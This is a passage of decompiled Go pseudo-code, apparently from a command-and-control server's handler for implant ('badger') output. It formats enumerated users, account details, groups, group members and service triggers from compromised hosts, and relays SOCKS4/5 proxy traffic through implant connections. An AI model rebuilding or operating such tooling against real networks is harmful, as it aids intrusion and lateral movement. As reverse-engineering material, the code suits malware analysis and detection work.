                          *((_QWORD *)&v2357 + 1) = &sTriggerType;
                          *(_QWORD *)&v2358 = &RTYPE_string;
                          *((_QWORD *)&v2358 + 1) = &sServiceTrigger_4;
                          v3119 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
                          v3120 = runtime.concatstring2(0, v2280, v2028, v3119._0, v3119._1);
                          v1782 = v3120._0;
                          v1783 = v3120._1;
                          break;
                        default:
LABEL_1989:
                          if ( v1503 == 2 && *v1504 == 12338 )
                          {
                            *(_QWORD *)&v2357 = &RTYPE_string;
                            *((_QWORD *)&v2357 + 1) = &sTriggerType;
                            *(_QWORD *)&v2358 = &RTYPE_string;
                            *((_QWORD *)&v2358 + 1) = &sServiceTrigger;
                            v3131 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
                            v3132 = runtime.concatstring2(0, v2280, v2028, v3131._0, v3131._1);
                            v1782 = v3132._0;
                            v1783 = v3132._1;
                          }
                          else
                          {
                            v2358 = 0;
                            *(_QWORD *)&v2357 = &RTYPE_string;
                            *((_QWORD *)&v2357 + 1) = &sTriggerType;
                            v1505 = runtime.convTstring(v2313[2], v2313[3]);
                            *(_QWORD *)&v2358 = &RTYPE_string;
                            *((_QWORD *)&v2358 + 1) = v1505;
                            v3133 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
                            v3134 = runtime.concatstring2(0, v2280, v2028, v3133._0, v3133._1);
                            v1782 = v3134._0;
                            v1783 = v3134._1;
                          }
                          break;
                      }
                      v2028 = v1783;
                      v2280 = v1782;
                      v2358 = 0;
                      *(_QWORD *)&v2357 = &RTYPE_string;
                      *((_QWORD *)&v2357 + 1) = &sTriggerSubtype;
                      v1506 = runtime.convTstring(v2313[4], v2313[5]);
                      *(_QWORD *)&v2358 = &RTYPE_string;
                      *((_QWORD *)&v2358 + 1) = v1506;
                      v3135 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
                      v3136 = runtime.concatstring2(0, v2280, v2028, v3135._0, v3135._1);
                      v1778 = (uint8 *)v3136._0;
                      v1779 = v3136._1;
LABEL_1966:
                      v1494 = v1945 + 1;
                      v1493 = v1860;
                    }
                  }
                }
                v3111 = runtime.concatstring2(0, v1778, v1779, unk_90EFF0, 1);
                v1480 = v3111._0;
                v1479 = v3111._1;
LABEL_1908:
                LODWORD(a8) = v1967 + 1;
                v299 = v2199;
                k = v2245;
                LODWORD(a6) = v1988;
                a7 = v1900;
                ii = v1479;
                a2 = v1480;
                v300 = v1967 + 1;
                break;
              default:
                goto LABEL_1945;
            }
          }
LABEL_1927:
          v2358 = 0;
          *(_QWORD *)&v2357 = &RTYPE_string;
          *((_QWORD *)&v2357 + 1) = &sServiceState;
          v1484 = runtime.convTstring(v2160[4], v2160[5]);
          *(_QWORD *)&v2358 = &RTYPE_string;
          *((_QWORD *)&v2358 + 1) = v1484;
          v3077 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
          v3078 = runtime.concatstring2(0, v2280, v2028, v3077._0, v3077._1);
          v1774 = v3078._0;
          v1775 = v3078._1;
          goto LABEL_1928;
        default:
          goto LABEL_1032;
      }
    }
    switch ( ii )
    {
      case 22953LL:
        if ( a7 <= 1 )
          goto LABEL_1046;
        v3375 = strings.Split(a6, a7, unk_90EFF0, 1);
        if ( v3375._1 == 0 )
          runtime.panicIndex(0, 0, 0);
        v1903 = v3375._1;
        v1928 = v333;
        v2206 = v3375._0;
        v2544 = strconv.ParseInt(*(_QWORD *)v3375._0, *(_QWORD *)(v3375._0 + 8LL), 16, 64);
        LODWORD(a2) = v2544._1;
        if ( v2544._1 != 0 )
          goto LABEL_1046;
        if ( v2544._0 == 10 )
        {
          if ( v1903 <= 1 )
            runtime.panicIndex(1, 0, 1);
          v2545 = strings.ToUpper(*(_QWORD *)(v2206 + 16));
          v2546 = runtime.concatstring3(v2093, "[*] Users on '", 14, v2545._0, v2545._1, "':\n\n", 4);
          v2125 = v2546._0;
          v1846 = v2546._1;
          v2086 = ((2 - v1928) >> 63) & 0x20;
          *(_QWORD *)&v2359 = &RTYPE_string;
          *((_QWORD *)&v2359 + 1) = &off_9114B0;
          *(_QWORD *)&v2360 = &RTYPE_string;
          *((_QWORD *)&v2360 + 1) = &sLastPasswordCh;
          *(_QWORD *)&v2361 = &RTYPE_string;
          *((_QWORD *)&v2361 + 1) = &sLastLogin;
          v2547 = fmt.Sprintf("%-30s%-25s%s", 12, &v2359, 3, 3);
          v2548 = runtime.concatstring3(
                    0,
                    v2125,
                    v1846,
                    v2547._0,
                    v2547._1,
                    "\n===============================================================================\n",
                    81);
          v1756 = v2548._0;
          v1757 = v2548._1;
          v2125 = v2548._0;
          v1846 = v2548._1;
          ii = v2206 + v2086;
          v2206 += v2086;
          v334 = v1903 - 2;
          v1903 -= 2LL;
          k = nullptr;
          a4 = 0;
          a6 = 0;
          while ( (__int64)k < v334 )
          {
            v2031 = a4;
            v2283 = a6;
            v1971 = k;
            v3379 = strings.Split(
                      *(_QWORD *)(16LL * (_QWORD)k + ii),
                      *(_QWORD *)(16LL * (_QWORD)k + ii + 8),
                      &unk_910A68,
                      1);
            if ( (__int64)v3379._1 >= 2 )
            {
              v2141 = (_QWORD *)v3379._0;
              v3043 = strings.Join(
                        v3379._0 + (((2 - v1465) >> 63) & 0x20uLL),
                        v3379._1 - 2LL,
                        v1465 - 2,
                        &unk_910A68,
                        1);
              str = (uint8 *)v3043._0;
              v2086 = v3043._1;
              v2359 = 0;
              v2360 = 0;
              v2361 = 0;
              v1468 = runtime.convTstring(*v2141, v2141[1]);
              *(_QWORD *)&v2359 = &RTYPE_string;
              *((_QWORD *)&v2359 + 1) = v1468;
              v3044 = runtime.concatstring2(0, v2141[2], v2141[3], " hours ago", 10);
              v1469 = runtime.convTstring(v3044._0, v3044._1);
              *(_QWORD *)&v2360 = &RTYPE_string;
              *((_QWORD *)&v2360 + 1) = v1469;
              v1470 = runtime.convTstring(str, v2086);
              *(_QWORD *)&v2361 = &RTYPE_string;
              *((_QWORD *)&v2361 + 1) = v1470;
              v3045 = fmt.Sprintf("%-30s%-25s%s\n", 13, &v2359, 3, 3);
              v3046 = runtime.concatstring2(0, v2283, v2031, v3045._0, v3045._1);
              v1467 = v3046._0;
              v1466 = v3046._1;
            }
            else
            {
              v1466 = v2031;
              v1467 = v2283;
            }
            k = v1971 + 1;
            ii = v2206;
            v334 = v1903;
            a4 = v1466;
            a6 = v1467;
            v1756 = v2125;
            v1757 = v1846;
          }
          if ( a4 > 1 )
          {
            v3047 = runtime.concatstring2(0, v1756, v1757, a6, a4);
            a4 = v3047._1;
            a6 = v3047._0;
          }
          a2 = a4;
          v1744 = (const char *)a6;
        }
        else if ( v2544._0 == 11 )
        {
          if ( v1903 <= 1 )
            runtime.panicIndex(1, 0, 1);
          LODWORD(ii) = v1903 - 2;
          if ( (__int64)(v1903 - 2) >= 12 )
          {
            v1903 -= 2LL;
            v2133 = *(_QWORD *)(v2206 + 16);
            v1853 = *(_QWORD *)(v2206 + 24);
            v2086 = ((2 - v1928) >> 63) & 0x20;
            v2556 = strings.ToUpper(*(_QWORD *)(v2086 + v2206));
            str = (uint8 *)v2556._0;
            len = v2556._1;
            v2557 = strings.ToUpper(v2133);
            memset(v2378, 0, sizeof(v2378));
            v2378[1]._0 = "[*] User '";
            v2378[1]._1 = 10;
            v2378[2]._0 = str;
            v2378[2]._1 = len;
            v2378[3]._0 = "' information on host '";
            v2378[3]._1 = 23;
            v2378[4] = v2557;
            v2378[5]._0 = "':\n\n";
            v2378[5]._1 = 4;
            v2558 = runtime.concatstrings(0, v2378, 6, 6);
            v2283 = v2558._0;
            v2031 = v2558._1;
            v2358 = 0;
            *(_QWORD *)&v2357 = &RTYPE_string;
            *((_QWORD *)&v2357 + 1) = &off_9114E0;
            v342 = runtime.convTstring(*(_QWORD *)(v2086 + v2206), *(_QWORD *)(v2086 + v2206 + 8));
            *(_QWORD *)&v2358 = &RTYPE_string;
            *((_QWORD *)&v2358 + 1) = v342;
            v2559 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
            v2560 = runtime.concatstring2(0, v2283, v2031, v2559._0, v2559._1);
            v2283 = v2560._0;
            v2031 = v2560._1;
            v2358 = 0;
            *(_QWORD *)&v2357 = &RTYPE_string;
            *((_QWORD *)&v2357 + 1) = &off_9114F0;
            v343 = runtime.convTstring(*(_QWORD *)(v2086 + v2206 + 16), *(_QWORD *)(v2086 + v2206 + 24));
            *(_QWORD *)&v2358 = &RTYPE_string;
            *((_QWORD *)&v2358 + 1) = v343;
            v2561 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
            v2562 = runtime.concatstring2(0, v2283, v2031, v2561._0, v2561._1);
            v2283 = v2562._0;
            v2031 = v2562._1;
            v2358 = 0;
            *(_QWORD *)&v2357 = &RTYPE_string;
            *((_QWORD *)&v2357 + 1) = &off_911500;
            v344 = runtime.convTstring(*(_QWORD *)(v2086 + v2206 + 32), *(_QWORD *)(v2206 + v2086 + 40));
            *(_QWORD *)&v2358 = &RTYPE_string;
            *((_QWORD *)&v2358 + 1) = v344;
            v2563 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
            v2564 = runtime.concatstring2(0, v2283, v2031, v2563._0, v2563._1);
            v2283 = v2564._0;
            v2031 = v2564._1;
            v2358 = 0;
            *(_QWORD *)&v2357 = &RTYPE_string;
            *((_QWORD *)&v2357 + 1) = &off_911510;
            v345 = runtime.convTstring(*(_QWORD *)(v2206 + v2086 + 48), *(_QWORD *)(v2206 + v2086 + 56));
            *(_QWORD *)&v2358 = &RTYPE_string;
            *((_QWORD *)&v2358 + 1) = v345;
            v2565 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
            v2566 = runtime.concatstring2(0, v2283, v2031, v2565._0, v2565._1);
            v2283 = v2566._0;
            v2031 = v2566._1;
            v2358 = 0;
            *(_QWORD *)&v2357 = &RTYPE_string;
            *((_QWORD *)&v2357 + 1) = &sAccountExpires;
            v346 = runtime.convTstring(*(_QWORD *)(v2206 + v2086 + 64), *(_QWORD *)(v2206 + v2086 + 72));
            *(_QWORD *)&v2358 = &RTYPE_string;
            *((_QWORD *)&v2358 + 1) = v346;
            v2567 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
            v2568 = runtime.concatstring2(0, v2283, v2031, v2567._0, v2567._1);
            v2283 = v2568._0;
            v2031 = v2568._1;
            v2358 = 0;
            *(_QWORD *)&v2357 = &RTYPE_string;
            *((_QWORD *)&v2357 + 1) = &sPasswordLastSe;
            v347 = runtime.convTstring(*(_QWORD *)(v2206 + v2086 + 80), *(_QWORD *)(v2206 + v2086 + 88));
            *(_QWORD *)&v2358 = &RTYPE_string;
            *((_QWORD *)&v2358 + 1) = v347;
            v2569 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
            v2570 = runtime.concatstring2(0, v2283, v2031, v2569._0, v2569._1);
            v2283 = v2570._0;
            v2031 = v2570._1;
            v2358 = 0;
            *(_QWORD *)&v2357 = &RTYPE_string;
            *((_QWORD *)&v2357 + 1) = &sLastLogon;
            v348 = runtime.convTstring(*(_QWORD *)(v2206 + v2086 + 96), *(_QWORD *)(v2206 + v2086 + 104));
            *(_QWORD *)&v2358 = &RTYPE_string;
            *((_QWORD *)&v2358 + 1) = v348;
            v2571 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
            v2572 = runtime.concatstring2(0, v2283, v2031, v2571._0, v2571._1);
            v2283 = v2572._0;
            v2031 = v2572._1;
            v2358 = 0;
            *(_QWORD *)&v2357 = &RTYPE_string;
            *((_QWORD *)&v2357 + 1) = &sBadPasswordCou;
            v349 = runtime.convTstring(*(_QWORD *)(v2206 + v2086 + 112), *(_QWORD *)(v2206 + v2086 + 120));
            *(_QWORD *)&v2358 = &RTYPE_string;
            *((_QWORD *)&v2358 + 1) = v349;
            v2573 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
            v2574 = runtime.concatstring2(0, v2283, v2031, v2573._0, v2573._1);
            v2283 = v2574._0;
            v2031 = v2574._1;
            v2358 = 0;
            *(_QWORD *)&v2357 = &RTYPE_string;
            *((_QWORD *)&v2357 + 1) = &sNoOfLogons;
            v350 = runtime.convTstring(*(_QWORD *)(v2206 + v2086 + 128), *(_QWORD *)(v2206 + v2086 + 136));
            *(_QWORD *)&v2358 = &RTYPE_string;
            *((_QWORD *)&v2358 + 1) = v350;
            v2575 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
            v2576 = runtime.concatstring2(0, v2283, v2031, v2575._0, v2575._1);
            v2283 = v2576._0;
            v2031 = v2576._1;
            v2358 = 0;
            *(_QWORD *)&v2357 = &RTYPE_string;
            *((_QWORD *)&v2357 + 1) = &sLogonServer;
            v351 = runtime.convTstring(*(_QWORD *)(v2206 + v2086 + 144), *(_QWORD *)(v2206 + v2086 + 152));
            *(_QWORD *)&v2358 = &RTYPE_string;
            *((_QWORD *)&v2358 + 1) = v351;
            v2577 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
            v2578 = runtime.concatstring2(0, v2283, v2031, v2577._0, v2577._1);
            v2283 = v2578._0;
            v2031 = v2578._1;
            v2358 = 0;
            *(_QWORD *)&v2357 = &RTYPE_string;
            *((_QWORD *)&v2357 + 1) = &sScriptPath;
            v352 = runtime.convTstring(*(_QWORD *)(v2206 + v2086 + 160), *(_QWORD *)(v2206 + v2086 + 168));
            *(_QWORD *)&v2358 = &RTYPE_string;
            *((_QWORD *)&v2358 + 1) = v352;
            v2579 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
            v2580 = runtime.concatstring2(0, v2283, v2031, v2579._0, v2579._1);
            v2283 = v2580._0;
            v2031 = v2580._1;
            v2358 = 0;
            *(_QWORD *)&v2357 = &RTYPE_string;
            *((_QWORD *)&v2357 + 1) = &sHomeDirectory;
            v353 = runtime.convTstring(*(_QWORD *)(v2206 + v2086 + 176), *(_QWORD *)(v2206 + v2086 + 184));
            *(_QWORD *)&v2358 = &RTYPE_string;
            *((_QWORD *)&v2358 + 1) = v353;
            v2581 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
            v2582 = runtime.concatstring2(0, v2283, v2031, v2581._0, v2581._1);
            v2283 = v2582._0;
            v2031 = v2582._1;
            if ( (__int64)v1903 >= 13
              && *(_QWORD *)(v2206 + v2086 + 200) == 1
              && **(_BYTE **)(v2206 + v2086 + 192) == 42 )
            {
              *(_QWORD *)&v2355 = &RTYPE_string;
              *((_QWORD *)&v2355 + 1) = &sIsPrivileged;
              v2583 = fmt.Sprintf("  - %-30s: Yes", 14, &v2355, 1, 1);
              v2584 = runtime.concatstring2(0, v2283, v2031, v2583._0, v2583._1);
              v1744 = (const char *)v2584._0;
              a2 = v2584._1;
            }
            else
            {
              *(_QWORD *)&v2355 = &RTYPE_string;
              *((_QWORD *)&v2355 + 1) = &sIsPrivileged;
              v2585 = fmt.Sprintf("  - %-30s: No", 13, &v2355, 1, 1);
              v2586 = runtime.concatstring2(0, v2283, v2031, v2585._0, v2585._1);
              v1744 = (const char *)v2586._0;
              a2 = v2586._1;
            }
          }
          else
          {
            a2 = 0;
            v1744 = nullptr;
          }
        }
        else
        {
          if ( v2544._0 == 12 )
          {
            if ( v1903 <= 1 )
              runtime.panicIndex(1, 0, 1);
            v2549 = strings.ToUpper(*(_QWORD *)(v2206 + 16));
            v2086 = ((2 - v1928) >> 63) & 0x20;
            v2550 = runtime.concatstring3(v2092, "[*] Groups on '", 15, v2549._0, v2549._1, "':\n\n", 4);
            v2124 = v2550._0;
            v1845 = v2550._1;
            *(_QWORD *)&v2357 = &RTYPE_string;
            *((_QWORD *)&v2357 + 1) = &sGroupName;
            *(_QWORD *)&v2358 = &RTYPE_string;
            *((_QWORD *)&v2358 + 1) = &off_911500;
            v2551 = fmt.Sprintf("%-50s%s", 7, &v2357, 2, 2);
            v2552 = runtime.concatstring3(
                      0,
                      v2124,
                      v1845,
                      v2551._0,
                      v2551._1,
                      "\n==============================================================\n",
                      64);
            v1758 = v2552._0;
            v1759 = v2552._1;
            v2124 = v2552._0;
            v1845 = v2552._1;
            v335 = v2206 + v2086;
            v2206 += v2086;
            v336 = v1903 - 2;
            v1903 -= 2LL;
            k = nullptr;
            a4 = 0;
            a6 = 0;
            while ( (__int64)k < v336 )
            {
              v2031 = a4;
              v2283 = a6;
              v1970 = k;
              v3378 = strings.Split(
                        *(_QWORD *)(16LL * (_QWORD)k + v335),
                        *(_QWORD *)(16LL * (_QWORD)k + v335 + 8),
                        &unk_90EFD8,
                        1);
              if ( (__int64)v3378._1 >= 2 )
              {
                v2140 = (_QWORD *)v3378._0;
                v3039 = strings.Join(v3378._0 + 16LL, v3378._1 - 1LL, v1460 - 1, &unk_90EFD8, 1);
                str = (uint8 *)v3039._0;
                v2086 = v3039._1;
                v2357 = 0;
                v2358 = 0;
                v1463 = runtime.convTstring(*v2140, v2140[1]);
                *(_QWORD *)&v2357 = &RTYPE_string;
                *((_QWORD *)&v2357 + 1) = v1463;
                v1464 = runtime.convTstring(str, v2086);
                *(_QWORD *)&v2358 = &RTYPE_string;
                *((_QWORD *)&v2358 + 1) = v1464;
                v3040 = fmt.Sprintf("%-50s%s\n", 8, &v2357, 2, 2);
                v3041 = runtime.concatstring2(0, v2283, v2031, v3040._0, v3040._1);
                v1462 = v3041._0;
                v1461 = v3041._1;
              }
              else
              {
                v1461 = v2031;
                v1462 = v2283;
              }
              k = v1970 + 1;
              v335 = v2206;
              v336 = v1903;
              a4 = v1461;
              a6 = v1462;
              v1758 = v2124;
              v1759 = v1845;
            }
            if ( a4 > 1 )
            {
              v3042 = runtime.concatstring2(0, v1758, v1759, a6, a4);
              a4 = v3042._1;
              a6 = v3042._0;
            }
            v341 = a4;
            ii = a6;
          }
          else if ( v2544._0 == 13 )
          {
            if ( v1903 <= 1 )
              runtime.panicIndex(1, 0, 1);
            v3376 = strings.Split(*(_QWORD *)(v2206 + 16), *(_QWORD *)(v2206 + 24), &unk_90EFD8, 1);
            if ( v3376._1 == 0 )
              runtime.panicIndex(0, 0, 0);
            v337 = *(_QWORD *)(v2206 + 16);
            v338 = *(_QWORD *)(v2206 + 24);
            v2132 = *(_QWORD *)v3376._0;
            v1852 = *(_QWORD *)(v3376._0 + 8LL);
            v3377 = strings.Split(v337, v338, &unk_90EFD8, 1);
            if ( v3377._1 <= 1u )
              runtime.panicIndex(1, v3377._1, v3377._1);
            v2553 = strings.ToUpper(*(_QWORD *)(v3377._0 + 16LL));
            str = (uint8 *)v2553._0;
            v2086 = v2553._1;
            v2554 = strings.ToUpper(v2132);
            v2555 = runtime.concatstring5(
                      0,
                      (unsigned int)"[*] Members of group '",
                      22,
                      (_DWORD)str,
                      v2086,
                      (unsigned int)"' on '",
                      6,
                      v2554._0,
                      v2554._1,
                      (__int64)"':\n\n",
                      4);
            v1760 = v2555._0;
            v1761 = v2555._1;
            v339 = v2206 + (((2 - v1928) >> 63) & 0x20);
            v2206 = v339;
            v340 = v1903 - 2;
            v1903 -= 2LL;
            for ( k = nullptr; (__int64)k < v340; k = (const char *)(a4 + 1) )
            {
              a4 = (__int64)k;
              v1458 = 16LL * (_QWORD)k;
              a6 = *(_QWORD *)(v339 + v1458 + 8);
              if ( a6 > 1 )
              {
                v2031 = v1761;
                v2283 = v1760;
                v2086 = a4;
                v2355 = 0;
                v1459 = runtime.convTstring(*(_QWORD *)(v1458 + v339), *(_QWORD *)(v1458 + v339 + 8));
                *(_QWORD *)&v2355 = &RTYPE_string;
                *((_QWORD *)&v2355 + 1) = v1459;
                v3037 = fmt.Sprintf("  - %s\n", 7, &v2355, 1, 1);
                v3038 = runtime.concatstring2(0, v2283, v2031, v3037._0, v3037._1);
                v1760 = v3038._0;
                v1761 = v3038._1;
                v339 = v2206;
                v340 = v1903;
                a4 = v2086;
              }
            }
            ii = v1760;
            v341 = v1761;
          }
          else
          {
            v341 = 0;
            ii = 0;
          }
          a2 = v341;
          v1744 = (const char *)ii;
        }
        goto LABEL_1277;
      case 22995LL:
        if ( a7 < 2 )
          goto LABEL_1046;
        v3366 = strings.Split(a6, a7, &unk_910A68, 1);
        if ( v3366._1 <= 1u )
          runtime.panicIndex(1, v3366._1, v3366._1);
        v1906 = v3366._1;
        v2211 = v3366._0;
        v2145 = *(_QWORD *)(v3366._0 + 16LL);
        v1864 = *(_QWORD *)(v3366._0 + 24LL);
        `sync.(*Mutex).Lock`(&stru_B898F0);
        v1811 = *(_BYTE *)runtime.mapaccess1_faststr(&`RTYPE_map[string]bool`, qword_B59120, v2145, v1864);
        `sync.(*Mutex).Unlock`(&stru_B898F0);
        LODWORD(ii) = v2211;
        if ( *(_QWORD *)(v2211 + 8) != 2 )
          goto LABEL_1046;
        k = *(const char **)v2211;
        if ( **(_WORD **)v2211 == 16705 )
        {
          a4 = v1906;
          if ( v1906 >= 5 )
          {
            `sync.(*Mutex).Lock`(&stru_B898F0);
            v2086 = *(_QWORD *)(v2211 + 72);
            str = *(uint8 **)(v2211 + 64);
            v354 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string]string`, qword_B59138, v2145, v1864);
            v354[1] = (void *)v2086;
            if ( dword_B89DB0 != 0 )
            {
              v356 = runtime.gcWriteBarrier2();
              v355 = str;
              *v356 = str;
              v356[1] = *v354;
            }
            else
            {
              v355 = str;
            }
            *v354 = v355;
            v2587 = runtime.mapaccess2_faststr(&`RTYPE_map[string]net.Conn`, qword_B59128, v2145, v1864);
            v1872 = *(_QWORD *)v2587._0;
            v2156 = *(_QWORD *)(v2587._0 + 8LL);
            `sync.(*Mutex).Unlock`(&stru_B898F0);
            if ( v2587._1 != 0 )
            {
              if ( v1811 != 0 )
              {
                v2359 = 0;
                v2360 = 0;
                v2361 = 0;
                v357 = runtime.convTstring(*(_QWORD *)(v2211 + 32), *(_QWORD *)(v2211 + 40));
                *(_QWORD *)&v2359 = &RTYPE_string;
                *((_QWORD *)&v2359 + 1) = v357;
                v358 = runtime.convTstring(*(_QWORD *)(v2211 + 48), *(_QWORD *)(v2211 + 56));
                *(_QWORD *)&v2360 = &RTYPE_string;
                *((_QWORD *)&v2360 + 1) = v358;
                v359 = runtime.convTstring(*(_QWORD *)(v2211 + 64), *(_QWORD *)(v2211 + 72));
                *(_QWORD *)&v2361 = &RTYPE_string;
                *((_QWORD *)&v2361 + 1) = v359;
                v2588 = fmt.Sprintf("SOCKS5-TCP-<>-ACCEPT-<>-%s:%s [%s]", 34, &v2359, 3, 3);
                v2086 = v2588._1;
                str = (uint8 *)v2588._0;
                v2402 = (`struct { F uintptr; .autotmp_593 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_593 string }`);
                v2402->.F = (uintptr)main.process_badger_output.func5;
                v2402->.autotmp_593.len = v2086;
                if ( dword_B89DB0 != 0 )
                {
                  v361 = runtime.gcWriteBarrier1();
                  v360 = str;
                  *v361 = str;
                }
                else
                {
                  v360 = str;
                }
                v2402->.autotmp_593.str = v360;
                runtime.newproc(v2402);
                v3454 = ((_3__QWORDs (__golang *)(__int64, void *, __int64, __int64))*(_QWORD *)(v1872 + 80))(
                          v2156,
                          off_B4FCF0,
                          qword_B4FCF8,
                          qword_B4FD00);
                LODWORD(a2) = v3454._1;
                LODWORD(ii) = v3454._2;
                if ( v3454._1 != 0 )
                {
                  v3368 = ((_2__QWORDs (__golang *)(_QWORD))*(_QWORD *)(v3454._1 + 24LL))(v3454._2);
                  v2355 = 0;
                  v362 = runtime.convTstring(v3368._0, v3368._1);
                  *(_QWORD *)&v2355 = &RTYPE_string;
                  *((_QWORD *)&v2355 + 1) = v362;
                  v2589 = fmt.Sprintf("Error writing socks5 proxyclient %s", 35, &v2355, 1, 1);
                  v2086 = v2589._1;
                  str = (uint8 *)v2589._0;
                  v2403 = (`struct { F uintptr; .autotmp_594 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_594 string }`);
                  v2403->.F = (uintptr)main.process_badger_output.func6;
                  v2403->.autotmp_594.len = v2086;
                  if ( dword_B89DB0 != 0 )
                  {
                    v364 = runtime.gcWriteBarrier1();
                    v363 = str;
                    *v364 = str;
                  }
                  else
                  {
                    v363 = str;
                  }
                  v2403->.autotmp_594.str = v363;
                  runtime.newproc(v2403);
                  v2590 = runtime.concatstring2(
                            0,
                            "sockettcp_send ",
                            15,
                            *(_QWORD *)(v2211 + 64),
                            *(_QWORD *)(v2211 + 72));
                  v3447 = main.parse_bgr_cmd(
                            (__int64)"server<ALT>;<ESC>;<End>;<INS>;<F10>;<F11>;<F12>;<F13>;<F14>;<F15>;<F16>;<F17>;<F18>;<F19>;<F20>;<F21>;<F22>;<F23>;<F24>;",
                            6,
                            v2392,
                            v2394,
                            (const char *)v2590._0,
                            v2590._1,
                            (__int64)&unk_84C120,
                            3,
                            1);
                  LODWORD(a2) = v3447._1;
                  LODWORD(ii) = v3447._2;
                }
              }
              else
              {
                v2359 = 0;
                v2360 = 0;
                v2361 = 0;
                v365 = runtime.convTstring(*(_QWORD *)(v2211 + 32), *(_QWORD *)(v2211 + 40));
                *(_QWORD *)&v2359 = &RTYPE_string;
                *((_QWORD *)&v2359 + 1) = v365;
                v366 = runtime.convTstring(*(_QWORD *)(v2211 + 48), *(_QWORD *)(v2211 + 56));
                *(_QWORD *)&v2360 = &RTYPE_string;
                *((_QWORD *)&v2360 + 1) = v366;
                v367 = runtime.convTstring(*(_QWORD *)(v2211 + 64), *(_QWORD *)(v2211 + 72));
                *(_QWORD *)&v2361 = &RTYPE_string;
                *((_QWORD *)&v2361 + 1) = v367;
                v2591 = fmt.Sprintf("SOCKS4-TCP-<>-ACCEPT-<>-%s:%s [%s]", 34, &v2359, 3, 3);
                v2086 = v2591._1;
                str = (uint8 *)v2591._0;
                v2404 = (`struct { F uintptr; .autotmp_595 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_595 string }`);
                v2404->.F = (uintptr)main.process_badger_output.func7;
                v2404->.autotmp_595.len = v2086;
                if ( dword_B89DB0 != 0 )
                {
                  v369 = runtime.gcWriteBarrier1();
                  v368 = str;
                  *v369 = str;
                }
                else
                {
                  v368 = str;
                }
                v2404->.autotmp_595.str = v368;
                runtime.newproc(v2404);
                v3453 = ((_3__QWORDs (__golang *)(__int64, void *, __int64, __int64))*(_QWORD *)(v1872 + 80))(
                          v2156,
                          off_B4FC90,
                          qword_B4FC98,
                          qword_B4FCA0);
                LODWORD(a2) = v3453._1;
                LODWORD(ii) = v3453._2;
                if ( v3453._1 != 0 )
                {
                  v3367 = ((_2__QWORDs (__golang *)(_QWORD))*(_QWORD *)(v3453._1 + 24LL))(v3453._2);
                  v2355 = 0;
                  v370 = runtime.convTstring(v3367._0, v3367._1);
                  *(_QWORD *)&v2355 = &RTYPE_string;
                  *((_QWORD *)&v2355 + 1) = v370;
                  v2592 = fmt.Sprintf("Error writing socks4 proxyclient %s", 35, &v2355, 1, 1);
                  v2086 = v2592._1;
                  str = (uint8 *)v2592._0;
                  v2405 = (`struct { F uintptr; .autotmp_596 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_596 string }`);
                  v2405->.F = (uintptr)main.process_badger_output.func8;
                  v2405->.autotmp_596.len = v2086;
                  if ( dword_B89DB0 != 0 )
                  {
                    v372 = runtime.gcWriteBarrier1();
                    v371 = str;
                    *v372 = str;
                  }
                  else
                  {
                    v371 = str;
                  }
                  v2405->.autotmp_596.str = v371;
                  runtime.newproc(v2405);
                  v2593 = runtime.concatstring2(
                            0,
                            "sockettcp_send ",
                            15,
                            *(_QWORD *)(v2211 + 64),
                            *(_QWORD *)(v2211 + 72));
                  v3448 = main.parse_bgr_cmd(
                            (__int64)"server<ALT>;<ESC>;<End>;<INS>;<F10>;<F11>;<F12>;<F13>;<F14>;<F15>;<F16>;<F17>;<F18>;<F19>;<F20>;<F21>;<F22>;<F23>;<F24>;",
                            6,
                            v2392,
                            v2394,
                            (const char *)v2593._0,
                            v2593._1,
                            (__int64)&unk_84C120,
                            3,
                            1);
                  LODWORD(a2) = v3448._1;
                  LODWORD(ii) = v3448._2;
                }
              }
            }
            goto LABEL_1046;
          }
        }
        else
        {
          a4 = v1906;
        }
        if ( *(_WORD *)k == 16961 && a4 >= 4 )
        {
          `sync.(*Mutex).Lock`(&stru_B898F0);
          v2594 = runtime.mapaccess2_faststr(&`RTYPE_map[string]net.Conn`, qword_B59128, v2145, v1864);
          v1871 = *(_QWORD *)v2594._0;
          v2155 = *(_QWORD *)(v2594._0 + 8LL);
          `sync.(*Mutex).Unlock`(&stru_B898F0);
          LODWORD(ii) = (unsigned __int8)v2594._1;
          if ( v2594._1 != 0 )
          {
            if ( v1811 != 0 )
            {
              v2357 = 0;
              v2358 = 0;
              v373 = runtime.convTstring(*(_QWORD *)(v2211 + 32), *(_QWORD *)(v2211 + 40));
              *(_QWORD *)&v2357 = &RTYPE_string;
              *((_QWORD *)&v2357 + 1) = v373;
              v374 = runtime.convTstring(*(_QWORD *)(v2211 + 48), *(_QWORD *)(v2211 + 56));
              *(_QWORD *)&v2358 = &RTYPE_string;
              *((_QWORD *)&v2358 + 1) = v374;
              v2595 = fmt.Sprintf("SOCKS5-TCP-XX-DENIED-XX-%s:%s", 29, &v2357, 2, 2);
              v2086 = v2595._1;
              str = (uint8 *)v2595._0;
              v2406 = (`struct { F uintptr; .autotmp_597 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_597 string }`);
              v2406->.F = (uintptr)main.process_badger_output.func9;
